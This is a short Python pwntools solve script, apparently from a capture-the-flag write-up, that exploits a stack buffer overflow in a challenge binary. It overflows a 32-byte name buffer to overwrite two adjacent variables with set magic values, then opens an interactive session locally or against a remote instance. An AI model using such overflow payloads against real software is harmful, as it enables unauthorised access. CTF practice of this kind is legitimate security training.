#!/usr/bin/env python3
# Run from writeup/:
#   python3 solve.py           -> local binary
#   python3 solve.py REMOTE    -> HOST:PORT below
from pwn import *

HOST = "localhost"  # instance: host from the instance panel
PORT = 1337         # instance: 443
SSL = False         # instance: True

if args.REMOTE:
    io = remote(HOST, PORT, ssl=SSL)
else:
    io = process("./chall", cwd="../src")

payload = b"A" * 32           # fill char name[32]
payload += b"!sus"            # access_code = 0x73757321 ("sus!" reversed, little endian)
payload += p32(0xdeadb0d1)    # body_status = bytes d1 b0 ad de

io.sendlineafter(b"name: ", payload)
io.interactive()
